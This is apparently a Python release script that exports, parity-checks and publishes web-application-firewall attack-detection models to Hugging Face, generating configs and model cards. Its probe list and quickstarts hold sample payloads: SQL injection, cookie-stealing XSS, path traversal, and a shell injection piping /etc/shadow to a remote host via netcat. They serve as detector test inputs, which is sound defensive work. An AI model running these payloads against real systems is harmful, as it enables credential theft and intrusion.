"""Package, verify, and publish all script-aligned WaFi WAF attack models to Hugging Face Hub.

Exports 10 clean folders under `checkpoints/hf-release/` (gitignored), named 1-to-1
after the training scripts in `huangyingting/wafi-models`:

  Experiments (`experiments/`):
    1. train-transformer/             <- experiments/transformer/train_transformer.py          (k2_splicehard)
    2. train-cnn/                     <- experiments/cnn/train_cnn.py                          (u1_k2data)
    3. train-student/                 <- experiments/student/train_student.py                  (t2_pad3)
    4. train-student-distill/         <- experiments/distillation/train_student_distill.py     (b1_mixed)
    5. train-deberta-teacher-xsmall/  <- experiments/distillation/train_deberta_teacher.py     (deberta_pad)
    6. train-deberta-teacher-base/    <- experiments/distillation/train_deberta_teacher.py     (deberta_base)
    7. pretrain-transformer-benign/   <- experiments/transformer/pretrain_transformer_benign.py (mix.pt)
    8. pretrain-cnn-benign/           <- experiments/cnn/pretrain_cnn_benign.py                (p2.pt)

  Production `wafi-ml` pipeline (`src/wafi_models/waf_attack/`):
    9. student-ngram-mlp-v6/          <- src/wafi_models/waf_attack/student_ngram_mlp.py       (wafi-attack-student-v6)
   10. teacher-deberta-v3/            <- src/wafi_models/waf_attack/teacher_deberta.py         (wafi-attack-teacher-v3)

Usage:
    uv run --no-sync python experiments/eval/export_hf_release.py
    uv run --no-sync python experiments/eval/export_hf_release.py --publish --repo-id huangyingting/wafi-models --public
"""

from __future__ import annotations

import argparse
import hashlib
import json
import shutil
import sys
from pathlib import Path
from typing import Any

import numpy as np
import torch
from safetensors import safe_open
from safetensors.torch import load_file, save_file

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "data"))
import paths  # noqa: F401
from cnn_model import CnnRecipe
from deberta_teacher_model import Deberta, TeacherRecipe
from paths import OUT as SHARED_DATA, REPO_ROOT, WORK
from student_distill_model import DistillRecipe
from student_model import BUDGETS, Recipe, Referee
from transformer_model import TransformerRecipe

CLASSES = [
    "sql",
    "lookup",
    "path",
    "xss",
    "shell",
    "template",
    "nosql",
    "ssrf",
    "xml",
    "deser",
    "ldap",
    "xpath",
    "code",
]

TEST_PROBES = [
    b"hello world",
    b"page=2&sort=asc",
    b"' UNION SELECT username,password FROM users-- ",
    b"<script>alert(document.cookie)</script>",
    b"../../../../etc/passwd",
    b"; cat /etc/shadow | nc 10.0.0.1 4444",
]


def sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def count_params(tensors: dict[str, torch.Tensor]) -> int:
    return sum(t.numel() for t in tensors.values())


def load_safetensors_meta(path: Path) -> dict[str, str]:
    with safe_open(str(path), framework="pt") as f:
        return dict(f.metadata() or {})


def verify_tensors_equal(src: dict[str, torch.Tensor], dst: dict[str, torch.Tensor], label: str) -> None:
    assert set(src) == set(dst), f"{label}: tensor keys differ"
    for k in src:
        assert torch.equal(src[k], dst[k]), f"{label}: tensor {k} is not bit-exact"


def compute_seed_calibration(ref_sel: Referee, ref_cnf: Referee, npz_path: Path) -> dict[str, Any]:
    npz = dict(np.load(npz_path))
    rep_sel = ref_sel.report(npz)
    rep_cnf = ref_cnf.report(npz)
    thresholds: dict[str, dict[str, float]] = {"uncapped": {}, "cap10": {}}
    confirm_fpr_at_selection_threshold: dict[str, float] = {}
    for b in BUDGETS:
        key = f"fpr_{b * 100:.1f}pct"
        cut_uncap = float(ref_sel.cutoff(npz["val"][ref_sel.benign], b, cap=None))
        cut_cap10 = float(ref_sel.cutoff(npz["val"][ref_sel.benign], b, cap=10))
        thresholds["uncapped"][key] = round(cut_uncap, 6)
        thresholds["cap10"][key] = round(cut_cap10, 6)
        confirm_fpr_at_selection_threshold[key] = round(
            100.0 * float((npz["val"][ref_cnf.benign] > cut_uncap).mean()), 3
        )
    return {
        "thresholds": thresholds,
        "selection_half": {
            "composite_uncapped": rep_sel["score"],
            "composite_cap10": rep_sel["caps"]["10"],
            "fpr_0.1pct": {
                "select_macro": rep_sel["0.001"]["select_macro"],
                "holdout_macro": rep_sel["0.001"]["holdout_macro"],
                "hold_long_miss": rep_sel["0.001"]["hold_long_miss"],
                "long_benign_alarm": rep_sel["0.001"]["long_benign_alarm"],
            },
            "fpr_0.5pct": {
                "select_macro": rep_sel["0.005"]["select_macro"],
                "holdout_macro": rep_sel["0.005"]["holdout_macro"],
                "hold_long_miss": rep_sel["0.005"]["hold_long_miss"],
                "long_benign_alarm": rep_sel["0.005"]["long_benign_alarm"],
            },
        },
        "confirmation_half": {
            "composite_uncapped": rep_cnf["score"],
            "composite_cap10": rep_cnf["caps"]["10"],
            "fpr_0.1pct": {
                "confirm_macro": rep_cnf["0.001"]["select_macro"],
                "confirm_long_miss": rep_cnf["0.001"]["long_miss"],
                "long_benign_alarm": rep_cnf["0.001"]["long_benign_alarm"],
            },
            "fpr_0.5pct": {
                "confirm_macro": rep_cnf["0.005"]["select_macro"],
                "confirm_long_miss": rep_cnf["0.005"]["long_miss"],
                "long_benign_alarm": rep_cnf["0.005"]["long_benign_alarm"],
            },
            "actual_fpr_using_selection_threshold_pct": confirm_fpr_at_selection_threshold,
        },
    }


def score_small_model_probes(recipe_obj: Any, weights_path: Path) -> np.ndarray:
    data = np.frombuffer(b"".join(TEST_PROBES), dtype=np.uint8)
    lengths = np.array([len(p) for p in TEST_PROBES], dtype=np.int64)
    views = np.zeros(len(TEST_PROBES), dtype=np.int64)
    table = recipe_obj.table(data, lengths, views)
    model = recipe_obj.model().to(table.start.device)
    model.load_state_dict(load_file(str(weights_path), device=str(table.start.device)), strict=True)
    model.eval()
    with torch.inference_mode():
        logits = table.forward(model, np.arange(len(TEST_PROBES)), drop=0.0)
    return logits.detach().cpu().numpy()


def export_small_family(
    *,
    release_dir: Path,
    folder_name: str,
    training_script: str,
    training_command: str,
    former_name: str,
    family: str,
    src_run_dir: Path,
    recipe_dict: dict[str, Any],
    recipe_cls: Any,
    seeds: list[int],
    final_report: dict[str, Any] | None,
    final_key: str | None,
    cpu_key: str | None,
    data_meta: dict[str, Any],
    ref_sel: Referee,
    ref_cnf: Referee,
    summary_blurb: str,
    readme_body: str,
) -> dict[str, Any]:
    out_dir = release_dir / folder_name
    out_dir.mkdir(parents=True, exist_ok=True)

    infer_recipe_dict = dict(recipe_dict)
    if "init" in infer_recipe_dict:
        infer_recipe_dict["init"] = ""
    recipe_obj = recipe_cls(**infer_recipe_dict)

    per_seed: dict[str, Any] = {}
    param_count = 0
    file_sizes_mib: dict[str, float] = {}
    extra_ckpts: dict[str, str] = {}

    for seed in seeds:
        dst_name = "model.safetensors" if seed == 1 else f"model_seed{seed}.safetensors"
        if seed != 1:
            extra_ckpts[f"seed{seed}"] = dst_name
        src_st = src_run_dir / f"seed{seed}.safetensors"
        src_npz = src_run_dir / f"seed{seed}.npz"
        dst_st = out_dir / dst_name
        src_meta = load_safetensors_meta(src_st)
        orig_tensors = load_file(str(src_st), device="cpu")
        tensors = {k: v.contiguous() for k, v in orig_tensors.items()}
        param_count = count_params(tensors)
        meta = {
            "format": "pt",
            "model_name": folder_name,
            "training_script": training_script,
            "former_experiment_id": former_name,
            "family": family,
            "seed": str(seed),
            "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
            "data_id": src_meta.get("data_id", ""),
            "recipe": json.dumps(recipe_dict, sort_keys=True),
        }
        save_file(tensors, str(dst_st), metadata=meta)
        file_sizes_mib[dst_name] = round(dst_st.stat().st_size / (1 << 20), 2)

        reloaded_tensors = load_file(str(dst_st), device="cpu")
        verify_tensors_equal(orig_tensors, reloaded_tensors, f"{folder_name} seed{seed}")
        orig_logits = score_small_model_probes(recipe_obj, src_st)
        new_logits = score_small_model_probes(recipe_obj, dst_st)
        max_diff = float(np.max(np.abs(orig_logits - new_logits)))
        assert max_diff < 1e-5, f"{folder_name} seed{seed} parity mismatch: {max_diff}"
        assert float(new_logits[2:, 0].min()) > float(new_logits[:2, 0].max()), (
            f"{folder_name} seed{seed} probe sanity failed"
        )

        cal = compute_seed_calibration(ref_sel, ref_cnf, src_npz)
        cal["file"] = dst_name
        cal["size_mib"] = file_sizes_mib[dst_name]
        cal["probe_parity_max_abs_diff"] = max_diff
        per_seed[f"seed{seed}"] = cal

    config: dict[str, Any] = {
        "model_name": folder_name,
        "training_script": training_script,
        "training_command": training_command,
        "former_experiment_id": former_name,
        "family": family,
        "version": "v1",
        "summary": summary_blurb,
        "dataset_repo": "huangyingting/wafi-datasets",
        "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
        "data_sha256": data_meta["sha256"],
        "dtype": "float32",
        "parameters": param_count,
        "primary_checkpoint": "model.safetensors",
        "primary_seed": 1,
        "additional_checkpoints": extra_ckpts,
        "weights_mib": file_sizes_mib,
        "output_schema": {
            "shape": [14],
            "index_0": "attack_logit",
            "indices_1_to_13": CLASSES,
            "decision_rule": "Flag request as attack when max_field_logit > threshold",
        },
        "recipe": recipe_dict,
        "thresholds": per_seed["seed1"]["thresholds"],
        "seeds": per_seed,
        "source_code": "https://github.com/huangyingting/wafi-models",
    }
    if final_report is not None and final_key is not None and cpu_key is not None:
        sel_3seed = final_report["selection_half"][final_key]
        cnf_3seed = final_report["confirmation_half"][final_key]
        pad_3seed = final_report["hidden_in_padding"][final_key]
        cpu_ms = final_report["cpu_ms"][cpu_key]
        config["three_seed_summary"] = {
            "selection_half_capped10": sel_3seed["caps"]["10"],
            "selection_half_uncapped": sel_3seed["score"],
            "confirmation_half_capped10": cnf_3seed["caps"]["10"],
            "confirmation_half_uncapped": cnf_3seed["score"],
            "confirmation_macro_0.1pct": cnf_3seed["0.001"]["select_macro"],
            "confirmation_macro_0.5pct": cnf_3seed["0.005"]["select_macro"],
            "holdout_macro_0.1pct": sel_3seed["0.001"]["holdout_macro"],
            "holdout_macro_0.5pct": sel_3seed["0.005"]["holdout_macro"],
            "holdout_long_miss_0.5pct": sel_3seed["0.005"]["hold_long_miss"],
            "padding_worst_recall_0.5pct": round(pad_3seed["0.005"]["worst"], 2),
            "long_benign_fpr_selection_0.5pct": sel_3seed["0.005"]["long_benign_alarm"],
            "long_benign_fpr_confirmation_0.5pct": cnf_3seed["0.005"]["long_benign_alarm"],
            "cpu_single_thread_ms": {"p50": cpu_ms[0], "p95": cpu_ms[1], "p99": cpu_ms[2]},
        }

    (out_dir / "config.json").write_text(json.dumps(config, indent=2) + "\n", encoding="utf-8")
    (out_dir / "README.md").write_text(readme_body.strip() + "\n", encoding="utf-8")
    return config


def export_deberta_teacher(
    *,
    release_dir: Path,
    folder_name: str,
    former_name: str,
    base_model: str,
    src_st: Path,
    partial_npz: Path,
    every_run_key: str,
    training_command: str,
    extra_notes: str,
    every_run: dict[str, Any],
    final_report: dict[str, Any],
    data_meta: dict[str, Any],
    ref_sel: Referee,
    ref_cnf: Referee,
) -> dict[str, Any]:
    from transformers import AutoConfig, AutoModelForSequenceClassification, AutoTokenizer

    out_dir = release_dir / folder_name
    out_dir.mkdir(parents=True, exist_ok=True)

    src_meta = load_safetensors_meta(src_st)
    src_tensors = load_file(str(src_st), device="cpu")
    hf_tensors: dict[str, torch.Tensor] = {}
    lang_tensors: dict[str, torch.Tensor] = {}
    for k, v in src_tensors.items():
        if k.startswith("base."):
            hf_tensors[k[len("base.") :]] = v.contiguous()
        else:
            lang_tensors[k] = v.contiguous()

    assert len(hf_tensors) == 202, f"{folder_name}: expected 202 HF tensors, got {len(hf_tensors)}"
    assert sorted(lang_tensors.keys()) == ["lang.bias", "lang.weight"], f"{folder_name}: unexpected aux keys"

    hf_cfg = AutoConfig.from_pretrained(
        base_model,
        local_files_only=True,
        num_labels=2,
        id2label={0: "BENIGN", 1: "ATTACK"},
        label2id={"BENIGN": 0, "ATTACK": 1},
    )
    hf_cfg.dtype = "float32"
    hf_cfg.architectures = ["DebertaV2ForSequenceClassification"]
    hf_cfg.save_pretrained(str(out_dir))

    tokenizer = AutoTokenizer.from_pretrained(base_model, local_files_only=True)
    tokenizer.save_pretrained(str(out_dir))

    model_st = out_dir / "model.safetensors"
    lang_st = out_dir / "lang_head.safetensors"
    save_file(
        hf_tensors,
        str(model_st),
        metadata={
            "format": "pt",
            "model_name": folder_name,
            "training_script": "experiments/distillation/train_deberta_teacher.py",
            "former_experiment_id": former_name,
            "base_model": base_model,
            "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
            "data_id": src_meta.get("data_id", ""),
        },
    )
    save_file(
        lang_tensors,
        str(lang_st),
        metadata={
            "format": "pt",
            "classes": json.dumps(CLASSES),
            "input": f"deberta pooler output ({hf_cfg.hidden_size}-d)",
        },
    )

    device = torch.device("cuda" if torch.cuda.is_available() else "cpu")
    orig_model = Deberta(base_model).to(device)
    orig_model.load_state_dict(load_file(str(src_st), device=str(device)), strict=True)
    orig_model.eval()

    hf_model = AutoModelForSequenceClassification.from_pretrained(str(out_dir), local_files_only=True).to(device)
    hf_model.eval()
    hf_tok = AutoTokenizer.from_pretrained(str(out_dir), local_files_only=True)

    probe_texts = [p.decode("utf-8", "replace") for p in TEST_PROBES]
    enc = hf_tok(probe_texts, padding=True, truncation=True, max_length=512, return_tensors="pt").to(device)
    with torch.inference_mode():
        orig_out = orig_model(enc["input_ids"])
        hf_out = hf_model(input_ids=enc["input_ids"], attention_mask=enc["attention_mask"]).logits
        hf_attack = hf_out[:, 1] - hf_out[:, 0]
        pooled = hf_model.pooler(
            hf_model.deberta(enc["input_ids"], attention_mask=enc["attention_mask"]).last_hidden_state
        )
        hf_lang = torch.nn.functional.linear(
            pooled,
            lang_tensors["lang.weight"].to(device),
            lang_tensors["lang.bias"].to(device),
        )

    attack_diff = float((orig_out[:, 0] - hf_attack).abs().max().item())
    lang_diff = float((orig_out[:, 1:] - hf_lang).abs().max().item())
    assert attack_diff < 1e-5, f"{folder_name} attack logit parity mismatch: {attack_diff}"
    assert lang_diff < 1e-5, f"{folder_name} lang head parity mismatch: {lang_diff}"
    assert float(hf_attack[2:].min().item()) > float(hf_attack[:2].max().item()), f"{folder_name} probe sanity failed"

    deb_npz = dict(np.load(partial_npz))
    val_scores = deb_npz["seed1"]
    thresholds: dict[str, dict[str, float]] = {"uncapped": {}, "cap10": {}}
    sel_macros: dict[str, float] = {}
    cnf_macros: dict[str, float] = {}
    cnf_fprs: dict[str, float] = {}
    for b in BUDGETS:
        key = f"fpr_{b * 100:.1f}pct"
        cut_uncap = float(ref_sel.cutoff(val_scores[ref_sel.benign], b, cap=None))
        cut_cap10 = float(ref_sel.cutoff(val_scores[ref_sel.benign], b, cap=10))
        thresholds["uncapped"][key] = round(cut_uncap, 6)
        thresholds["cap10"][key] = round(cut_cap10, 6)
        sel_macros[key] = round(float(100.0 * (ref_sel.weight[0].T @ (val_scores[ref_sel.attack] > cut_uncap)).mean()), 3)
        cnf_macros[key] = round(float(100.0 * (ref_cnf.weight[0].T @ (val_scores[ref_cnf.attack] > cut_uncap)).mean()), 3)
        cnf_fprs[key] = round(100.0 * float((val_scores[ref_cnf.benign] > cut_uncap).mean()), 3)

    t_scores = every_run["teachers"]["scores"][every_run_key]
    mean_cap10 = round(
        (
            t_scores["0.001"]["select_macro"]
            + t_scores["0.001"]["group1_macro"]
            + t_scores["0.005"]["select_macro"]
            + t_scores["0.005"]["group1_macro"]
        )
        / 4.0,
        2,
    )
    model_mib = round(model_st.stat().st_size / (1 << 20), 2)
    lang_mib = round(lang_st.stat().st_size / (1 << 20), 4)
    total_params = count_params(hf_tensors) + count_params(lang_tensors)
    recipe_dict = json.loads(src_meta.get("recipe", "{}")) or TeacherRecipe().dump()

    wafi_cfg = {
        "model_name": folder_name,
        "training_script": "experiments/distillation/train_deberta_teacher.py",
        "training_command": training_command,
        "former_experiment_id": former_name,
        "family": "deberta_teacher",
        "role": "offline_teacher",
        "version": "v1",
        "base_model": base_model,
        "base_model_license": "MIT",
        "dataset_repo": "huangyingting/wafi-datasets",
        "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
        "data_sha256": data_meta["sha256"],
        "dtype": "float32",
        "parameters": total_params,
        "hf_parameters": count_params(hf_tensors),
        "aux_lang_head_file": "lang_head.safetensors",
        "weights_mib": {"model.safetensors": model_mib, "lang_head.safetensors": lang_mib},
        "windowing": {
            "window_tokens": 510,
            "overlap_tokens": 64,
            "max_sequence_length": 512,
            "aggregation": "max over windows, max over request fields",
        },
        "output_schema": {
            "hf_logits_shape": [2],
            "hf_id2label": {"0": "BENIGN", "1": "ATTACK"},
            "attack_score_formula": "logits[:, 1] - logits[:, 0]",
            "aux_lang_head_classes": CLASSES,
            "decision_rule": "Flag request as attack when max_field_score > threshold",
        },
        "recipe": recipe_dict,
        "thresholds": thresholds,
        "metrics_seed1": {
            "selection_half_uncapped_macro_pct": sel_macros,
            "confirmation_half_uncapped_macro_pct": cnf_macros,
            "confirmation_half_actual_fpr_at_selection_threshold_pct": cnf_fprs,
            "partial_teacher_comparison_cap10": {
                "note": final_report["teacher"]["note"],
                "select_0.1pct": t_scores["0.001"]["select_macro"],
                "group1_unseen_0.1pct": t_scores["0.001"]["group1_macro"],
                "select_0.5pct": t_scores["0.005"]["select_macro"],
                "group1_unseen_0.5pct": t_scores["0.005"]["group1_macro"],
                "mean": mean_cap10,
                "long_benign_alarm_0.5pct": t_scores["0.005"]["long_benign_alarm"],
            },
        },
        "parity_check": {
            "attack_logit_max_abs_diff": attack_diff,
            "lang_head_max_abs_diff": lang_diff,
        },
        "source_code": "https://github.com/huangyingting/wafi-models",
    }
    if every_run_key == "deberta-v3-xsmall":
        wafi_cfg["metrics_seed1"]["ensemble_with_train_transformer_cap10_mean"] = final_report["teacher"]["k2+xsmall"][4]

    (out_dir / "wafi_config.json").write_text(json.dumps(wafi_cfg, indent=2) + "\n", encoding="utf-8")

    readme = f"""# `{folder_name}`

Offline WAF attack detection **teacher** trained by [`experiments/distillation/train_deberta_teacher.py`](https://github.com/huangyingting/wafi-models/blob/main/experiments/distillation/train_deberta_teacher.py), fine-tuned from [`{base_model}`](https://huggingface.co/{base_model}) (MIT) on [`huangyingting/wafi-datasets`](https://huggingface.co/datasets/huangyingting/wafi-datasets) (`20261231_v3.4`).

> **Former internal ID:** `{former_name}` (seed 1, full training split).  
> **Reproduce:** `{training_command}`

## Highlights

- **Parameters:** {total_params / 1e6:.2f}M (`model.safetensors`: {model_mib:.2f} MiB FP32; optional 13-class auxiliary head in `lang_head.safetensors`).
- **HF `transformers`-native:** Loads directly with `AutoModelForSequenceClassification` and `AutoTokenizer` (202/202 matching weights, `0.0` parity diff).
- **Selection-half macro recall (uncapped, 1 seed):** **{sel_macros['fpr_0.1pct']:.2f}%** at 0.1% FPR · **{sel_macros['fpr_0.5pct']:.2f}%** at 0.5% FPR.
- **Untouched confirmation-half macro recall (at selection threshold):** **{cnf_macros['fpr_0.1pct']:.2f}%** ({cnf_fprs['fpr_0.1pct']:.3f}% actual FPR) · **{cnf_macros['fpr_0.5pct']:.2f}%** ({cnf_fprs['fpr_0.5pct']:.3f}% actual FPR).
- **Partial cap-10 teacher benchmark (selection + unseen group 1):** **{mean_cap10:.2f}** mean ({t_scores['0.001']['select_macro']}% / {t_scores['0.001']['group1_macro']}% at 0.1%, {t_scores['0.005']['select_macro']}% / {t_scores['0.005']['group1_macro']}% at 0.5%; long-field benign FPR {t_scores['0.005']['long_benign_alarm']}%).
{extra_notes}

## Files

| File | Description |
| --- | --- |
| `model.safetensors` | Standard HF `DebertaV2ForSequenceClassification` weights (202 tensors, FP32) |
| `config.json` | Standard HF model config (`0: BENIGN`, `1: ATTACK`) |
| `tokenizer.json`, `tokenizer_config.json` | DeBERTa-v3 fast SentencePiece tokenizer |
| `lang_head.safetensors` | Optional 13-class auxiliary attack-language linear head (`{hf_cfg.hidden_size} -> 13`) on top of pooler output |
| `wafi_config.json` | Training script, recipe, windowing spec (`510` tokens / `64` overlap), calibrated thresholds, and metrics |

## Quickstart

```python
import torch
from transformers import AutoModelForSequenceClassification, AutoTokenizer

repo = "huangyingting/wafi-models"
sub = "{folder_name}"

tokenizer = AutoTokenizer.from_pretrained(repo, subfolder=sub)
model = AutoModelForSequenceClassification.from_pretrained(repo, subfolder=sub).eval()

values = ["page=2&sort=asc", "' UNION SELECT username,password FROM users-- "]
batch = tokenizer(values, padding=True, truncation=True, max_length=512, return_tensors="pt")
with torch.inference_mode():
    logits = model(**batch).logits
    attack_scores = (logits[:, 1] - logits[:, 0]).tolist()

# Selection-half calibrated thresholds (uncapped request FPR):
#   0.1% FPR: {thresholds['uncapped']['fpr_0.1pct']}
#   0.5% FPR: {thresholds['uncapped']['fpr_0.5pct']}
print(attack_scores)
```
"""
    (out_dir / "README.md").write_text(readme.strip() + "\n", encoding="utf-8")
    return wafi_cfg


def export_pretrained_encoder(
    *,
    release_dir: Path,
    folder_name: str,
    training_script: str,
    training_command: str,
    former_name: str,
    src_pt: Path,
    src_json: Path,
    data_meta: dict[str, Any],
    summary_blurb: str,
    readme_body: str,
) -> dict[str, Any]:
    out_dir = release_dir / folder_name
    out_dir.mkdir(parents=True, exist_ok=True)

    state = torch.load(str(src_pt), map_location="cpu", weights_only=True)
    assert isinstance(state, dict) and all(isinstance(v, torch.Tensor) for v in state.values()), (
        f"{folder_name}: expected pure tensor state_dict"
    )
    tensors = {k: v.contiguous() for k, v in state.items()}
    meta_json = json.loads(src_json.read_text("utf-8"))

    dst_st = out_dir / "model.safetensors"
    save_file(
        tensors,
        str(dst_st),
        metadata={
            "format": "pt",
            "model_name": folder_name,
            "training_script": training_script,
            "former_experiment_id": former_name,
            "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
            "steps": str(meta_json.get("steps", "")),
        },
    )
    reloaded = load_file(str(dst_st), device="cpu")
    verify_tensors_equal(state, reloaded, folder_name)

    cfg = {
        "model_name": folder_name,
        "training_script": training_script,
        "training_command": training_command,
        "former_experiment_id": former_name,
        "role": "masked_byte_benign_pretrained_encoder",
        "summary": summary_blurb,
        "dataset_repo": "huangyingting/wafi-datasets",
        "dataset_snapshot_id": data_meta["dataset_snapshot_id"],
        "dtype": "float32",
        "parameters": count_params(tensors),
        "tensor_count": len(tensors),
        "weights_file": "model.safetensors",
        "weights_mib": round(dst_st.stat().st_size / (1 << 20), 2),
        "pretrain_steps": meta_json.get("steps"),
        "pretrain_batch_rows": meta_json.get("rows"),
        "recipe": meta_json.get("recipe", {}),
        "source_code": "https://github.com/huangyingting/wafi-models",
    }
    (out_dir / "config.json").write_text(json.dumps(cfg, indent=2) + "\n", encoding="utf-8")
    (out_dir / "README.md").write_text(readme_body.strip() + "\n", encoding="utf-8")
    return cfg


def export_legacy_student_v6(*, release_dir: Path) -> dict[str, Any]:
    from wafi_models.waf_attack.student_ngram_mlp import StudentScorer

    folder_name = "student-ngram-mlp-v6"
    out_dir = release_dir / folder_name
    out_dir.mkdir(parents=True, exist_ok=True)
    src_root = REPO_ROOT / "checkpoints/wafi-attack-student-v6"

    device = torch.device("cuda" if torch.cuda.is_available() else "cpu")
    seed_summaries: dict[str, Any] = {}
    for seed in [1, 2, 3]:
        s_src = src_root / f"seed{seed}"
        s_dst = out_dir / f"seed{seed}"
        s_dst.mkdir(parents=True, exist_ok=True)
        for fn in ["student_config.json", "student_model.safetensors", "student_model_int8.safetensors"]:
            shutil.copy2(s_src / fn, s_dst / fn)
        for fn in ["student_model.safetensors", "student_model_int8.safetensors"]:
            verify_tensors_equal(
                load_file(str(s_src / fn), device="cpu"),
                load_file(str(s_dst / fn), device="cpu"),
                f"{folder_name} seed{seed} {fn}",
            )
        scorer = StudentScorer(s_dst, device)
        probe_scores = scorer(
            [
                "[SLOT:query] [METHOD:GET] page=2&sort=asc",
                "[SLOT:query] [METHOD:GET] ' UNION SELECT username,password FROM users-- ",
            ]
        )
        assert float(probe_scores[1]) > float(probe_scores[0]), f"{folder_name} seed{seed} probe failed"
        scfg = json.loads((s_dst / "student_config.json").read_text("utf-8"))
        seed_summaries[f"seed{seed}"] = {
            "fp16_mib": round((s_dst / "student_model.safetensors").stat().st_size / (1 << 20), 2),
            "int8_mib": round((s_dst / "student_model_int8.safetensors").stat().st_size / (1 << 20), 2),
            "temperature": scfg.get("temperature"),
            "thresholds": scfg.get("thresholds"),
        }

    s1_cfg = json.loads((out_dir / "seed1/student_config.json").read_text("utf-8"))
    cfg = {
        "model_name": folder_name,
        "training_script": "src/wafi_models/waf_attack/student_ngram_mlp.py",
        "training_command": "uv run wafi-ml train-student --config configs/waf_attack_student_v6.yaml --seeds 1 2 3",
        "former_experiment_id": "wafi-attack-student-v6",
        "family": "legacy_wafi_ml_student",
        "version": "v6",
        "dataset_repo": "huangyingting/wafi-datasets",
        "dataset_snapshot_id": s1_cfg.get("dataset_snapshot_id"),
        "parameters": 4209838,
        "formats": ["fp16 (student_model.safetensors)", "int8 (student_model_int8.safetensors)"],
        "seeds": seed_summaries,
        "note": "Legacy v6 Student trained via `wafi-ml` (128-byte windows, v3.2 dataset). Superseded by `train-transformer` and `train-student` for standalone detection; retained for `wafi-ml` compatibility and INT8 quantization reference.",
        "source_code": "https://github.com/huangyingting/wafi-models",
    }
    (out_dir / "config.json").write_text(json.dumps(cfg, indent=2) + "\n", encoding="utf-8")
    readme = """# `student-ngram-mlp-v6`

Legacy `v6` WAF attack Student trained by [`src/wafi_models/waf_attack/student_ngram_mlp.py`](https://github.com/huangyingting/wafi-models/blob/main/src/wafi_models/waf_attack/student_ngram_mlp.py) (`uv run wafi-ml train-student --config configs/waf_attack_student_v6.yaml --seeds 1 2 3`).

> **Former local folder:** `wafi-attack-student-v6` (`20261231_v3.2` dataset, 128-byte windows, 3 seeds).  
> **Superseded by:** `train-transformer` (best accuracy) and `train-student` (best pure Student) on `20261231_v3.4`. Retained for `wafi-ml` CLI compatibility and INT8 quantized weights (`4.16 MiB`).

## Files

- `seed1/`, `seed2/`, `seed3/`: each contains `student_config.json`, `student_model.safetensors` (FP16, 8.03 MiB), and `student_model_int8.safetensors` (row-quantized INT8 embedding + FP16 heads, 4.16 MiB).
- `config.json`: consolidated metadata and thresholds across all 3 seeds.

See [`MODEL_CARD.md`](https://github.com/huangyingting/wafi-models/blob/main/MODEL_CARD.md) for the full `v6` evaluation report.
"""
    (out_dir / "README.md").write_text(readme.strip() + "\n", encoding="utf-8")
    return cfg


def export_legacy_teacher_v3(*, release_dir: Path) -> dict[str, Any]:
    from transformers import AutoModelForSequenceClassification, AutoTokenizer

    folder_name = "teacher-deberta-v3"
    out_dir = release_dir / folder_name
    out_dir.mkdir(parents=True, exist_ok=True)
    src_dir = REPO_ROOT / "checkpoints/wafi-attack-teacher-v3"

    # Copy only clean inference files (exclude teacher_logits.npz and teacher_logits.mined.jsonl)
    for fn in ["config.json", "model.safetensors", "tokenizer.json", "tokenizer_config.json", "wafi_eval_summary.json"]:
        shutil.copy2(src_dir / fn, out_dir / fn)

    verify_tensors_equal(
        load_file(str(src_dir / "model.safetensors"), device="cpu"),
        load_file(str(out_dir / "model.safetensors"), device="cpu"),
        folder_name,
    )
    tok = AutoTokenizer.from_pretrained(str(out_dir), local_files_only=True)
    model = AutoModelForSequenceClassification.from_pretrained(str(out_dir), local_files_only=True).eval()
    batch = tok(
        ["page=2&sort=asc", "' UNION SELECT username,password FROM users-- "],
        padding=True,
        truncation=True,
        max_length=384,
        return_tensors="pt",
    )
    with torch.inference_mode():
        logits = model(**batch).logits
        scores = (logits[:, 1] - logits[:, 0]).tolist()
    assert scores[1] > scores[0], f"{folder_name} probe failed"

    summary = json.loads((out_dir / "wafi_eval_summary.json").read_text("utf-8"))
    model_mib = round((out_dir / "model.safetensors").stat().st_size / (1 << 20), 2)
    wafi_cfg = {
        "model_name": folder_name,
        "training_script": "src/wafi_models/waf_attack/teacher_deberta.py",
        "training_command": "uv run wafi-ml train-teacher --config configs/waf_attack_teacher_v3.yaml",
        "former_experiment_id": "wafi-attack-teacher-v3",
        "family": "legacy_wafi_ml_teacher",
        "version": "v3",
        "base_model": summary.get("base_model", "microsoft/deberta-v3-xsmall"),
        "base_model_license": "MIT",
        "dataset_repo": "huangyingting/wafi-datasets",
        "dataset_snapshot_id": summary.get("dataset_snapshot_id"),
        "parameters": sum(p.numel() for p in model.parameters()),
        "weights_mib": model_mib,
        "temperature": summary.get("temperature"),
        "thresholds": summary.get("thresholds"),
        "note": "Legacy v3 DeBERTa-v3-xsmall teacher trained via `wafi-ml` on v2.1 with hard-negative mining and temperature scaling. Superseded by `train-deberta-teacher-xsmall` and `train-deberta-teacher-base` on v3.4.",
        "source_code": "https://github.com/huangyingting/wafi-models",
    }
    (out_dir / "wafi_config.json").write_text(json.dumps(wafi_cfg, indent=2) + "\n", encoding="utf-8")

    readme = f"""# `teacher-deberta-v3`

Legacy `v3` DeBERTa-v3-xsmall Teacher trained by [`src/wafi_models/waf_attack/teacher_deberta.py`](https://github.com/huangyingting/wafi-models/blob/main/src/wafi_models/waf_attack/teacher_deberta.py) (`uv run wafi-ml train-teacher --config configs/waf_attack_teacher_v3.yaml`).

> **Former local folder:** `wafi-attack-teacher-v3` (`{summary.get('dataset_snapshot_id')}` dataset, max_len `384`, temperature `{summary.get('temperature')}`).  
> **Superseded by:** `train-deberta-teacher-xsmall` and `train-deberta-teacher-base` on `20261231_v3.4`. Retained for `wafi-ml` and `crates/wafi-classifier` backward compatibility.

## Quickstart

```python
import torch
from transformers import AutoModelForSequenceClassification, AutoTokenizer

repo = "huangyingting/wafi-models"
sub = "teacher-deberta-v3"

tok = AutoTokenizer.from_pretrained(repo, subfolder=sub)
model = AutoModelForSequenceClassification.from_pretrained(repo, subfolder=sub).eval()
batch = tok(["page=2&sort=asc", "' UNION SELECT 1,2-- "], padding=True, truncation=True, max_length=384, return_tensors="pt")
with torch.inference_mode():
